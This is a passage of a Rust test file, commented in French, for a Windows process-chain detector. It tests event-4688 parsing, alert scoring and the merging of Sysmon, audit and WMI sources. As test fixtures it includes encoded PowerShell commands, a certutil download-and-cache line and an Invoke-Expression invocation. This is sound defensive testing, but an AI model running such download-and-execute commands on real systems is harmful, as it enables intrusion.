    for (nom, chemin) in [("svchost", r"C:\Users\x\AppData\Local\Temp\svchost.exe"), ("taskhostw", r"C:\Users\Public\taskhostw.exe")] {
        let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, nom, 100), (300, "cmd", 200), (400, "certutil", 200)],
                                           &[(100, &explorateur), (200, chemin)]);
        arbre.signaler(300, 5, "PowerShell obscurci ou qui télécharge du code");
        arbre.signaler(400, 7, "connexion vers une adresse inconnue");
        let chaines = arbre.chaines();
        assert_eq!(chaines.len(), 1, "{chemin}");
        assert_eq!(chaines[0].racine, nom);
        let a = arbre.alertes(&chaines);
        assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.niveau.as_str(), a.score)).collect::<Vec<_>>(), [("CHA-001", "Critique", 12)], "{chemin}");
    }
    // Le vrai programme système (chemin exact sous le dossier Windows) et l'Explorateur réel restent des racines : deux
    // étapes sans lien que leur lanceur ne forment pas une chaîne
    for lanceur in [200, 100] {
        let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "svchost", 100), (300, "cmd", lanceur), (400, "certutil", lanceur)],
                                           &[(100, &explorateur), (200, &svchost)]);
        arbre.signaler(300, 5, "PowerShell obscurci ou qui télécharge du code");
        arbre.signaler(400, 7, "connexion vers une adresse inconnue");
        let chaines = arbre.chaines();
        assert_eq!(chaines.len(), 2, "lanceur {lanceur}");
        assert!(arbre.alertes(&chaines).is_empty(), "lanceur {lanceur}");
    }
    // Un nom système dans un autre dossier de Windows (pas le chemin exact) n'est pas une racine
    let tasks = format!(r"{dossier}\Tasks\svchost.exe");
    let mut arbre = arbre_avec_chemins(&[(200, "svchost", 4), (300, "cmd", 200), (400, "certutil", 200)], &[(200, &tasks)]);
    arbre.signaler(300, 5, "a");
    arbre.signaler(400, 7, "b");
    assert_eq!(arbre.chaines().len(), 1);
    // Chemin inconnu (illisible) : pas une racine, sens prudent (la chaîne continue)
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (300, "cmd", 100), (400, "certutil", 100)], &[]);
    arbre.signaler(300, 5, "a");
    arbre.signaler(400, 7, "b");
    assert_eq!(arbre.chaines().len(), 1);
}

#[test]
fn cha_001_positif() {
    // Deux signaux dans la même descendance, score cumulé au seuil (12) : une alerte Critique, une seule fois par niveau
    let mut arbre = arbre_de_test();
    arbre.signaler(300, 5, "PowerShell obscurci ou qui télécharge du code");
    arbre.signaler(400, 7, "connexion vers une adresse inconnue");
    let chaines = arbre.chaines();
    let a = arbre.alertes(&chaines);
    assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.niveau.as_str(), a.score)).collect::<Vec<_>>(), [("CHA-001", "Critique", 12)]);
    assert!(arbre.alertes(&chaines).is_empty(), "pas de nouvelle alerte au même score");
    // Score plus haut : nouvelle alerte
    arbre.signaler(200, 3, "écriture dans un dossier de démarrage");
    let chaines = arbre.chaines();
    assert_eq!(arbre.alertes(&chaines).len(), 1);
}

// ------------------------------------------------------------ couverture ATT&CK, lot 1 : règles de processus sur les 4688

/// Événement 4688 tel que le rend le journal Sécurité (champs utiles seulement)
fn xml_4688(pid: &str, image: &str, ligne: Option<&str>, ppid: &str, parent: Option<&str>) -> String {
    let mut x = format!("<Event><System><EventID>4688</EventID></System><EventData><Data Name='SubjectUserSid'>S-1-5-21-1-2-3-1001</Data>\
        <Data Name='NewProcessId'>{pid}</Data><Data Name='NewProcessName'>{image}</Data><Data Name='ProcessId'>{ppid}</Data>");
    if let Some(l) = ligne {
        x += &format!("<Data Name='CommandLine'>{l}</Data>");
    }
    if let Some(p) = parent {
        x += &format!("<Data Name='ParentProcessName'>{p}</Data>");
    }
    x + "</EventData></Event>"
}

#[test]
fn attack_lot1_4688_parseur() {
    use crate::processus::{lire_4688, pid_4688, LIGNE_MAX};
    let d = crate::evenements::donnees(&xml_4688("0x1a2c", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        Some("powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"), "0x3e8", Some(r"C:\Windows\System32\cmd.exe")));
    let c = lire_4688(&d).expect("4688 complet");
    assert_eq!((c.pid, c.ppid), (0x1a2c, Some(1000)));
    assert!(c.image.ends_with("powershell.exe") && c.ligne_commande.as_deref().unwrap().starts_with("powershell -enc"));
    assert_eq!(c.parent_image.as_deref(), Some(r"C:\Windows\System32\cmd.exe"));
    // PID : hexadécimal préfixé seulement ; sans préfixe, vide, nul, signe, trop long ou non hexadécimal : refusé
    assert_eq!(pid_4688(" 0X10 "), Some(16));
    for v in ["1234", "0x", "0x0", "0x+1", "0x-1", "0x123456789", "0xzz", "", "  "] {
        assert_eq!(pid_4688(v), None, "{v:?}");
    }
    // Champs absents : sans PID ou sans programme, rien ; ligne de commande ou parent absents ou vides : None
    assert!(lire_4688(&crate::evenements::donnees(&xml_4688("1234", r"C:\a.exe", None, "0x4", None))).is_none());
    assert!(lire_4688(&crate::evenements::donnees(&xml_4688("0x10", "  ", None, "0x4", None))).is_none());
    let c = lire_4688(&crate::evenements::donnees(&xml_4688("0x10", r"C:\a.exe", Some("   "), "zz", None))).unwrap();
    assert_eq!((c.ligne_commande, c.ppid, c.parent_image), (None, None, None));
    // Ligne de commande très longue : bornée
    let longue = "a".repeat(LIGNE_MAX + 5000);
    let c = lire_4688(&crate::evenements::donnees(&xml_4688("0x10", r"C:\a.exe", Some(&longue), "0x4", None))).unwrap();
    assert_eq!(c.ligne_commande.unwrap().chars().count(), LIGNE_MAX);
    // Mini-fuzz : aucun texte reçu ne fait paniquer le parseur
    let valide = xml_4688("0x1a2c", r"C:\x\powershell.exe", Some("powershell -c 1"), "0x3e8", Some(r"C:\x\cmd.exe"));
    crate::tests::torturer_texte(&valide, &mut |t| {
        let _ = lire_4688(&crate::evenements::donnees(t));
    });
}

#[test]
fn attack_lot1_source_des_regles_de_processus() {
    use crate::collectes::Note;
    use crate::processus::{audit_analyse, note_audit};
    // Sans Sysmon : l'audit analyse s'il est actif ou partiel, sinon WMI
    assert!(audit_analyse(Note::Active as u8) && audit_analyse(Note::Partielle as u8));
    for n in [Note::Inconnue, Note::Indisponible, Note::Desactivee] {
        assert!(!audit_analyse(n as u8), "{n:?}");
    }
    let geree = || Some("Poste géré par domaine Active Directory : la baseline est en lecture seule".to_string());
    let libre = || None;
    // État de la collecte : jamais « rien de suspect » quand l'audit manque, repli sur WMI toujours dit
    assert_eq!(note_audit(true, Some(3), true, (5, 0), false, &libre), (Note::Active, String::new()));
    let (n, r) = note_audit(false, Some(1), true, (0, 0), true, &libre);
    assert!(n == Note::Indisponible && r.contains("journal Sécurité illisible") && r.contains("WMI"), "{r}");
    let (n, r) = note_audit(true, None, true, (0, 0), false, &libre);
    assert!(n == Note::Indisponible && r.contains("illisible"), "{r}");
    let (n, r) = note_audit(true, Some(2), true, (0, 0), false, &libre);
    assert!(n == Note::Desactivee && r.contains("non activé") && r.contains("WMI"), "audit jamais activé : {r}");
    let (n, r) = note_audit(true, Some(0), true, (0, 0), true, &libre);
    assert!(n == Note::Indisponible && r.contains("coupé"), "audit coupé après avoir été actif : {r}");
    let (n, r) = note_audit(true, Some(0), true, (0, 0), false, &geree);
    assert!(n == Note::Desactivee && r.contains("WMI") && r.contains("lecture seule"), "poste géré : repli dit : {r}");
    let (n, r) = note_audit(true, Some(1), false, (3, 0), false, &libre);
    assert!(n == Note::Partielle && r.contains("ligne de commande absente"), "réglage de la ligne de commande coupé : {r}");
    let (n, _) = note_audit(true, Some(1), true, (0, 4), false, &libre);
    assert_eq!(n, Note::Partielle, "4688 vus sans ligne de commande");
    assert_eq!(note_audit(true, Some(1), true, (0, 0), false, &libre).0, Note::Active, "aucun 4688 vu : rien n'indique un manque");
    // Couverture publiée : audit actif, PRC-002 n'est plus dégradée ; audit absent, WMI partiel : dégradée
    use crate::collectes::{besoins, couverture, Collecte, Couverture, EtatPublie};
    let etat = |audit: EtatPublie| move |c| match c {
        Collecte::AuditProcessus => audit.clone(),
        Collecte::WmiProcessus => EtatPublie::Partielle("p".into()),
        _ => EtatPublie::Desactivee("d".into()),
    };
    assert_eq!(couverture(besoins("PRC-002"), &etat(EtatPublie::Active)), Couverture::Assuree);
    assert_eq!(couverture(besoins("PRC-002"), &etat(EtatPublie::Desactivee("n".into()))), Couverture::Degradee);
}

#[test]
fn attack_lot1_processus_termine_detecte_par_son_4688() {
    use crate::collectes::Note;
    use crate::processus::{InfoProcessus, Processus};
    // Le défaut corrigé : sans Sysmon, un PowerShell bref était déjà terminé quand WMI l'interrogeait. Le 4688 porte
    // tout (programme, ligne de commande, parent) : PRC-002 se lève sans que le processus vive encore
    let p = Processus::nouveau();
    p.regler_audit_test(Note::Active);
    let x = xml_4688("0xfffff0", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        Some("powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"),
        "0xfffff4", Some(r"C:\Windows\System32\cmd.exe"));
    p.traiter_4688(&x);
    let a = std::mem::take(&mut *p.detections.lock().unwrap());
    assert_eq!(a.iter().map(|a| a.regle.as_str()).collect::<Vec<_>>(), ["PRC-002"]);
    assert_eq!(a[0].parent, r"C:\Windows\System32\cmd.exe");
    assert_eq!(p.creations.lock().unwrap().len(), 1, "création transmise à l'arbre des chaînes");
    assert_eq!(p.source_publiee(), "Audit 4688");
    // Même création relue (passage d'une source à l'autre) : une seule alerte
    p.traiter_4688(&x);
    assert!(p.detections.lock().unwrap().is_empty(), "une seule alerte par création");
    // Témoin négatif : PowerShell ordinaire, aucune alerte
    p.traiter_4688(&xml_4688("0xfffff8", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", Some("powershell.exe -NoProfile -File C:\\scripts\\sauvegarde.ps1"), "0xfffff4", None));
    assert!(p.detections.lock().unwrap().is_empty(), "PowerShell ordinaire");
    // Prérelecture de #244, D1 : audit noté actif mais aucun 4688 livré (audit coupé depuis le dernier relevé, journal
    // bloqué) : la création vue par WMI alerte quand même ; son 4688, s'il arrive ensuite, est fusionné
    let q = Processus::nouveau();
    q.regler_audit_test(Note::Active);
    let trace = InfoProcessus::pour_test(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        Some("powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"),
        Some(r"C:\Windows\System32\cmd.exe"));
    q.analyser(0xfffff0, &trace);
    assert_eq!(q.detections.lock().unwrap().len(), 1, "audit actif sans 4688 : WMI alerte");
    q.traiter_4688(&x);
    assert_eq!(q.detections.lock().unwrap().len(), 1, "4688 de la même création fusionné");
    // Audit jamais activé : un 4688 qui arriverait quand même est analysé (aucune source n'est tue)
    let r = Processus::nouveau();
    r.regler_audit_test(Note::Desactivee);
    r.traiter_4688(&x);
    assert_eq!(r.detections.lock().unwrap().len(), 1);
    assert_eq!(r.creations.lock().unwrap().len(), 1);
}

/// Sysmon, 4688 et WMI d'une même création : une seule alerte ; Sysmon muet : le 4688 alerte. La source publiée n'est
/// « Sysmon » que si une création en est arrivée récemment (mesure en VM du 2026-11-30)
#[test]
fn sysmon_et_audit_fusionnes_source_dite_seulement_si_vue() {
    use crate::collectes::Note;
    use crate::processus::{nom_origine_connu, source_de, InfoProcessus, Processus};
    const LIGNE: &str = "powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
    const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    let x = xml_4688("0xfffff0", PS, Some(LIGNE), "0xfffff4", Some(r"C:\Windows\System32\cmd.exe"));
    let s = format!("<Event><System><EventID>1</EventID></System><EventData><Data Name='ProcessId'>{}</Data><Data Name='Image'>{PS}</Data>\
        <Data Name='CommandLine'>{LIGNE}</Data><Data Name='OriginalFileName'>PowerShell.EXE</Data></EventData></Event>", 0xfffff0);
    let dns = |_: &str, _: &str| {};
    let p = Processus::nouveau();
    p.regler_audit_test(Note::Active);
    assert_eq!(p.source_publiee(), "Audit 4688", "aucune création de Sysmon : source jamais dite Sysmon");
    p.traiter_sysmon(&s, &dns);
    assert_eq!(p.source_publiee(), "Sysmon");
    p.traiter_4688(&x);
    let a = std::mem::take(&mut *p.detections.lock().unwrap());
    assert_eq!(a.iter().map(|a| a.regle.as_str()).collect::<Vec<_>>(), ["PRC-002"], "doublon fusionné");
    // 4688 d'abord, puis Sysmon
    let p = Processus::nouveau();
    p.traiter_4688(&x);
    p.traiter_sysmon(&s, &dns);
    assert_eq!(p.detections.lock().unwrap().len(), 1, "doublon fusionné, ordre inverse");
    // Trace WMI de la même création, après les deux autres
    let trace = InfoProcessus::pour_test(PS, Some(LIGNE), Some(r"C:\Windows\System32\cmd.exe"));
    p.traiter_sysmon(&s, &dns);
    p.analyser(0xfffff0, &trace);
    assert_eq!(p.detections.lock().unwrap().len(), 1, "trois sources, une alerte");
    // Copie renommée : le nom d'origine n'est lu que par Sysmon, avant ou après le 4688 ; une seule alerte
    const X: &str = r"C:\t\outil.exe";
    let x2 = xml_4688("0xffff00", X, Some("outil.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"), "0xfffff4", None);
    let s2 = s.replace(PS, X).replace("powershell.exe -NoProfile", "outil.exe -NoProfile").replace(&0xfffff0.to_string(), &0xffff00.to_string());
    for sysmon_avant in [true, false] {
        let p = Processus::nouveau();
        if sysmon_avant { p.traiter_sysmon(&s2, &dns) }
        p.traiter_4688(&x2);
        if !sysmon_avant {
            assert!(p.detections.lock().unwrap().is_empty(), "sans Sysmon : copie renommée non vue (limite)");
            p.traiter_sysmon(&s2, &dns);
        }
        assert_eq!(p.detections.lock().unwrap().len(), 1, "copie renommée, Sysmon avant : {sysmon_avant}");
    }
    // Sysmon sans événement 1 : seul un événement 22 arrive
    let p = Processus::nouveau();
    p.regler_audit_test(Note::Active);
    p.traiter_sysmon("<Event><System><EventID>22</EventID></System><EventData><Data Name='QueryName'>a.example</Data><Data Name='QueryResults'>-</Data></EventData></Event>", &dns);
    assert_eq!(p.source_publiee(), "Audit 4688", "une requête DNS n'est pas une création");
    p.traiter_4688(&x);
    assert_eq!(p.detections.lock().unwrap().len(), 1, "le 4688 alerte");
    assert_eq!(source_de(true, Note::Active as u8, "WMI"), "Sysmon");
    assert_eq!(source_de(false, Note::Partielle as u8, "WMI"), "Audit 4688");
    assert_eq!(source_de(false, Note::Desactivee as u8, "WMI"), "WMI");
    // Câblage : le nom d'origine lu par Sysmon n'est pas perdu quand WMI relit le même programme
    let c = include_str!("processus.rs");
    let i = &c[c.find("fn interroger(").unwrap()..];
    assert!(i[..i.find("\n    }").unwrap()].contains("nom_origine_connu("), "nom d'origine gardé");
    // La lecture WMI remplace toujours l'entrée : un PID réutilisé par le même programme ne garde pas la ligne de l'ancien (T-2)
    assert!(!i[..i.find("\n    }").unwrap()].contains("if "), "entrée du cache remplacée sans condition");
    let i = &c[c.find("pub(crate) fn traiter_4688").unwrap()..];
    assert!(i[..i.find("pub fn source_publiee").unwrap()].contains("nom_origine_connu("), "nom d'origine gardé après l'analyse du 4688");
    let connu = InfoProcessus::pour_test(r"C:\t\x.exe", None, None).avec_nom_origine("PowerShell.EXE");
    assert_eq!(nom_origine_connu(Some(&connu), r"c:\T\x.exe").as_deref(), Some("PowerShell.EXE"));
    assert!(nom_origine_connu(Some(&connu.vieilli_test(std::time::Duration::from_secs(121))), r"C:\t\x.exe").is_none(), "plus de 120 s");
    let connu = InfoProcessus::pour_test(r"C:\t\x.exe", None, None).avec_nom_origine("PowerShell.EXE");
    assert!(nom_origine_connu(Some(&connu), r"C:\t\autre.exe").is_none() && nom_origine_connu(None, r"C:\t\x.exe").is_none());
}

/// Prérelecture Sysmon : même raison vue deux fois (PRC-003 Alerte par le 4688, puis Critique par le nom d'origine de
/// Sysmon) : la chaîne garde le score le plus fort et son code, et les techniques des deux ; l'inverse n'affaiblit rien
#[test]
fn chaine_meme_raison_garde_le_plus_fort() {
    for fort_avant in [false, true] {
        let mut a = crate::chaines::Arbre::default();
        let faible = (5, vec!["T1105".to_string()], "PRC-003#certutil");
        let fort = (10, vec!["T1003.001".to_string()], "PRC-003#comsvcs");
        for (s, t, c) in if fort_avant { [fort, faible] } else { [faible, fort] } {
            a.signaler_code(910, s, "même raison", &t, c);
        }
        assert_eq!(a.signaux_test(910), 1, "une seule raison");
        let (score, techniques, code) = a.signal_test(910);
        assert_eq!((score, code.as_str()), (10, "PRC-003#comsvcs"), "fort avant : {fort_avant}");
        assert!(techniques.contains(&"T1105".to_string()) && techniques.contains(&"T1003.001".to_string()) && techniques.len() == 2);
    }
}

/// Prérelecture Sysmon, n° 1 : Sysmon signale avant que l'arbre connaisse le processus, puis son 4688 arrive : le signal est gardé ; un signal
/// d'avant la création (ancien processus de ce PID) est effacé, comme celui d'une entrée remplacée (T-1)
#[test]
fn sysmon_signal_garde_quand_le_4688_arrive_apres() {
    use std::time::{Duration, SystemTime};
    let maintenant = crate::commun::filetime(SystemTime::now());
    let nes = |avant_s: u64| Some(maintenant - Duration::from_secs(avant_s).as_nanos() as u64 / 100);
    let mut a = crate::chaines::Arbre::default();
    a.signaler(900, 5, "PRC-002");
    a.creation_a(900, Some(100), r"C:\W\powershell.exe", None, nes(5));
    assert_eq!(a.signaux_test(900), 1, "création d'avant le signal : gardé");
    a.signaler(901, 5, "ancien");
    a.creation_a(901, Some(100), r"C:\W\powershell.exe", None, Some(maintenant + 600_000_000));
    assert_eq!(a.signaux_test(901), 0, "création d'après le signal : celui d'un ancien processus");
    a.signaler(902, 5, "sans heure");
    a.creation_a(902, Some(100), r"C:\W\powershell.exe", None, None);
    assert_eq!(a.signaux_test(902), 0, "heure inconnue : effacé, comme avant");
    a.creation_a(903, Some(100), r"C:\W\cmd.exe", None, nes(60));
    a.signaler(903, 5, "de l'ancien ou du nouveau : indécidable");
    a.creation_a(903, Some(100), r"C:\W\notepad.exe", None, nes(1));
    assert_eq!(a.signaux_test(903), 0, "PID réutilisé, encore dans l'arbre : effacé (limite : le signal du nouveau aussi)");
}

/// Prérelecture de #244 : la boucle WMI analyse chaque création, sans filtre selon l'état de l'audit (D1) ; ce test
/// verrouille le source, la boucle n'étant pas appelable hors de Windows
#[test]
fn attack_lot1_boucle_wmi_sans_filtre() {
    let p = include_str!("processus.rs");
    let debut = p.find("for evenement in flux.flatten() {").expect("boucle WMI");
    let fin = p[debut..].find("// Flux terminé").expect("fin de la boucle WMI") + debut;
    let boucle = &p[debut..fin];
    assert!(boucle.contains("moi.analyser(pid, &info);"), "la boucle WMI n'analyse plus");
    assert!(!boucle.contains("audit_analyse") && !boucle.contains("moi.audit"), "filtre de l'audit revenu dans la boucle WMI");
    let t = &p[p.find("pub(crate) fn traiter_4688").unwrap()..];
    let t = &t[..t.find("pub fn source_publiee").unwrap()];
    // L'état de l'audit peut y demander une relecture de son état (réveil), jamais empêcher l'analyse : aucun retour
    // anticipé conditionné par l'audit
    assert!(t.contains("self.analyser(c.pid, &info);"), "traiter_4688 n'analyse plus");
    assert!(!regex::Regex::new(r"audit_analyse\([^)]*\)\)\s*\{\s*return").unwrap().is_match(t), "filtre de l'audit dans traiter_4688");
    assert!(!t.contains("if audit_analyse"), "analyse conditionnée par l'audit dans traiter_4688");
}

/// Après l'installation, la baseline active l'audit des créations de processus : un 4688 reçu alors que l'audit est noté
/// inactif demande une relecture de son état (la page Santé ne dit plus « non activé » pendant 5 min) ; audit déjà actif :
/// aucune relecture demandée
#[test]
fn attack_lot1_4688_recu_audit_inactif_relu() {
    use crate::collectes::Note;
    use crate::processus::Processus;
    let x = xml_4688("0x10", r"C:\Windows\notepad.exe", Some("notepad"), "0x4", None);
    let p = Processus::nouveau();
    p.regler_audit_test(Note::Desactivee);
    p.traiter_4688(&x);
    assert!(p.reveil_demande_test(), "audit noté inactif, 4688 reçu : relecture demandée");
    let q = Processus::nouveau();
    q.regler_audit_test(Note::Active);
    q.traiter_4688(&x);
    assert!(!q.reveil_demande_test());
}

/// Constat T-2, suite (cause établie par T-1) : une connexion de gh portait « PowerShell obscurci » parce que son PID
/// avait été, 25 min plus tôt, un cmd qui lançait pwsh … Invoke-Expression, et que l'entrée du cache d'informations de
/// processus était lue avant que le 4688 de gh la remplace. Une entrée n'est prêtée qu'au même programme (chemin complet
/// identique à celui du programme qui tient la connexion) : l'ancienne ligne n'est jamais attribuée au nouveau
#[test]
fn processus_cache_pid_reutilise_jamais_prete() {
    use crate::collectes::Note;
    use crate::processus::Processus;
    let cmd = r"C:\Windows\System32\cmd.exe";
    let p = Processus::nouveau();
    p.regler_audit_test(Note::Active);
    p.traiter_4688(&xml_4688("0xfffff0", cmd, Some("cmd /c pwsh -NoProfile -c Invoke-Expression $s"), "0xfffff4", None));
    let gh = r"C:\Program Files\GitHub CLI\gh.exe";
    let lue = p.infos(0xfffff0, gh);
    assert!(lue.as_ref().and_then(|i| i.ligne_commande.as_deref()).is_none_or(|l| !l.contains("Invoke-Expression")),
            "ligne du cmd prêtée à gh : {:?}", lue.map(|i| i.ligne_commande));
    // Le même programme garde son entrée (chemin comparé sans tenir compte de la casse) ; chemin inconnu : rien
    assert!(p.infos(0xfffff0, &cmd.to_uppercase()).and_then(|i| i.ligne_commande).is_some_and(|l| l.contains("Invoke-Expression")));
    assert!(p.infos(0xfffff0, "").is_none(), "programme de la connexion inconnu : entrée non vérifiable, ignorée");
    use crate::processus::meme_programme;
    assert!(meme_programme(cmd, r"c:\windows\system32\CMD.EXE"));
    assert!(!meme_programme("cmd.exe", cmd), "nom seul (trace WMI) : non vérifiable");
    assert!(!meme_programme(cmd, r"C:\Users\Public\cmd.exe"));
}

#[test]
fn attack_lot1_une_alerte_par_creation_et_cache_wmi() {
    use crate::processus::{deja_signale, info_depuis_4688, Creation4688, InfoProcessus};
    use std::time::{Duration, Instant};
    let mut vus = std::collections::HashMap::new();
    let t = Instant::now();
    assert!(!deja_signale(&mut vus, 50, r"C:\x\PowerShell.exe", "PRC-002", false, t));
    assert!(deja_signale(&mut vus, 50, "powershell.exe", "PRC-002", false, t + Duration::from_secs(5)), "même création vue par l'autre source");
    assert!(!deja_signale(&mut vus, 50, "powershell.exe", "PRC-005", false, t + Duration::from_secs(5)), "règle plus forte vue par l'autre source");
    assert!(!deja_signale(&mut vus, 50, r"C:\x\cmd.exe", "PRC-002", false, t + Duration::from_secs(6)), "PID réutilisé par un autre programme");
    // Prérelecture de #244, D2 : même PID, même programme, création nouvelle deux minutes plus tard : elle alerte
    assert!(!deja_signale(&mut vus, 50, "powershell.exe", "PRC-002", false, t + Duration::from_secs(120)), "création nouvelle sous le même PID");
    // Prérelecture Sysmon, n° 7 : alerte plus forte de la même règle (nom d'origine vu par Sysmon seulement) : jamais absorbée ; l'inverse l'est
    let mut vus = std::collections::HashMap::new();
    assert!(!deja_signale(&mut vus, 60, r"C:\x\certutil.exe", "PRC-003", false, t));
    assert!(!deja_signale(&mut vus, 60, r"C:\x\certutil.exe", "PRC-003", true, t), "Critique après Alerte");
    assert!(deja_signale(&mut vus, 60, r"C:\x\certutil.exe", "PRC-003", true, t));
    assert!(!deja_signale(&mut vus, 61, r"C:\x\certutil.exe", "PRC-003", true, t));
    assert!(deja_signale(&mut vus, 61, r"C:\x\certutil.exe", "PRC-003", false, t), "Alerte après Critique");
    // Ligne de commande absente du 4688 : reprise du cache WMI du même programme, jamais d'un autre
    let c = Creation4688 { pid: 9, image: r"C:\W\powershell.exe".into(), ligne_commande: None, ppid: Some(8), parent_image: None, heure: None };
    let wmi = InfoProcessus::pour_test(r"C:\W\powershell.exe", Some("powershell -enc AAAA"), Some(r"C:\W\cmd.exe"));
    let i = info_depuis_4688(&c, Some(&wmi));
    assert_eq!((i.ligne_commande.as_deref(), i.parent_chemin.as_deref()), (Some("powershell -enc AAAA"), Some(r"C:\W\cmd.exe")));
    let autre = InfoProcessus::pour_test(r"C:\W\notepad.exe", Some("notepad x"), None);
    assert_eq!(info_depuis_4688(&c, Some(&autre)).ligne_commande, None);
}

#[test]
fn attack_lot1_cha_001_processus_bref_garde_son_parent() {
    // Un enfant bref de cmd (PID 600), déjà terminé à la lecture de la liste : sans sa création (4688), il n'a pas de
    // parent dans l'arbre et ses signaux ne s'ajoutent pas à ceux de cmd ; avec elle, la chaîne atteint le seuil
    let mut sans = arbre_de_test();
    sans.signaler(200, 5, "PowerShell obscurci ou qui télécharge du code");
    sans.signaler(600, 7, "détournement d'outil Windows (LOLBin)");
    assert!(sans.alertes(&sans.chaines()).is_empty(), "sans la création, aucune chaîne");
    let mut arbre = arbre_de_test();
    arbre.creation(600, Some(200), r"C:\Windows\System32\certutil.exe", Some("certutil -urlcache -f http://x/y z"));
    arbre.signaler(200, 5, "PowerShell obscurci ou qui télécharge du code");
    arbre.signaler(600, 7, "détournement d'outil Windows (LOLBin)");
    let a = arbre.alertes(&arbre.chaines());
    assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.score)).collect::<Vec<_>>(), [("CHA-001", 12)]);
    // La liste suivante (sans l'enfant terminé) ne l'efface pas ; un PID réutilisé par un autre programme le remplace
    let mut liste: std::collections::HashMap<u32, crate::natif::InfoListe> = std::collections::HashMap::new();
    liste.insert(200, crate::natif::InfoListe { nom: "cmd".into(), parent: 100 });
    arbre.maj(&liste);
    // Audit de #244, S244-01 : un 4688 en retard (ancien processus du PID 200) n'efface pas les signaux de cmd, vivant
    arbre.creation(200, Some(100), r"C:\Windows\System32\whoami.exe", None);
    arbre.signaler(200, 1, "autre indice");
    assert_eq!(arbre.chaines().iter().map(|c| c.score).max(), Some(13), "signaux du processus vivant gardés");
    arbre.creation(600, Some(500), r"C:\Windows\notepad.exe", None);
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "PID réutilisé : signaux de l'ancien programme effacés");
}

#[test]
fn cha_001_negatif() {
    // Un seul signal fort (14) : pas une chaîne ; deux signaux sous le seuil (11) : rien
    let mut arbre = arbre_de_test();
    arbre.signaler(400, 14, "connexion vers une adresse inconnue");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "un seul signal");
    let mut arbre = arbre_de_test();
    arbre.signaler(300, 5, "PowerShell obscurci ou qui télécharge du code");
    arbre.signaler(400, 6, "connexion vers une adresse inconnue");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "sous le seuil");
    // Deux signaux dans deux descendances distinctes de l'Explorateur (racine) : deux chaînes, aucune au seuil
    let mut arbre = arbre_de_test();
    arbre.signaler(400, 7, "connexion vers une adresse inconnue");
    arbre.signaler(500, 7, "connexion vers une adresse inconnue");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "racines distinctes");
}

// ------------------------------------------------------------ CHA-001 : faux positifs du poste (audit du 2026-11-23, T-1)
// Jeux synthétiques qui reproduisent les motifs observés sur un poste de développement (aucune donnée du poste) : PID
// de parent réutilisé, entrée périmée gardée une heure, programmes lancés par le service, outil qui relance des
// centaines de fois la même commande encodée sous le même parent

fn liste_t1(processus: &[(u32, &str, u32)]) -> std::collections::HashMap<u32, crate::natif::InfoListe> {
    processus.iter().map(|&(pid, nom, parent)| (pid, crate::natif::InfoListe { nom: nom.into(), parent })).collect()
}

/// Consigne du mainteneur : un PID réutilisé par un processus de même nom, un signal sur chacun des deux processus :
/// aucune chaîne commune (avant : les deux signaux s'ajoutaient sur le même nœud, 14 points, alerte Critique)
#[test]
fn t1_pid_reutilise_meme_nom_aucune_chaine_commune() {
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (200, "bash", 4)], &[]);
    arbre.creation(300, Some(100), r"C:\P\pwsh.exe", Some("pwsh -c a"));
    arbre.signaler(300, 7, "premier pwsh");
    // Le premier pwsh se termine (absent de deux listes), puis le PID 300 est repris par un autre pwsh
    arbre.maj(&liste_t1(&[(100, "outil", 4), (200, "bash", 4)]));
    arbre.maj(&liste_t1(&[(100, "outil", 4), (200, "bash", 4)]));
    arbre.creation(300, Some(200), r"C:\P\pwsh.exe", Some("pwsh -c b"));
    arbre.signaler(300, 7, "second pwsh");
    let chaines = arbre.chaines();
    assert!(chaines.iter().all(|c| c.noeuds.iter().all(|n| !n.raisons.contains("premier"))), "signaux de l'ancien processus effacés");
    assert!(arbre.alertes(&chaines).is_empty());
    // Même parent, même nom, deux créations (deux 4688) : deux processus, jamais un seul nœud qui cumule
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4)], &[]);
    arbre.creation(300, Some(100), r"C:\P\pwsh.exe", Some("pwsh -c a"));
    arbre.signaler(300, 7, "premier pwsh");
    arbre.creation(300, Some(100), r"C:\P\pwsh.exe", Some("pwsh -c a"));
    arbre.signaler(300, 7, "second pwsh");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "même nom, même parent");
    // Vu par la liste seulement : absent d'une liste (terminé), puis de retour sous le même nom et le même parent :
    // un autre processus (un processus terminé ne revient pas)
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (300, "pwsh", 100)], &[]);
    arbre.signaler(300, 7, "premier pwsh");
    arbre.maj(&liste_t1(&[(100, "outil", 4)]));
    arbre.maj(&liste_t1(&[(100, "outil", 4), (300, "pwsh", 100)]));
    arbre.signaler(300, 7, "second pwsh");
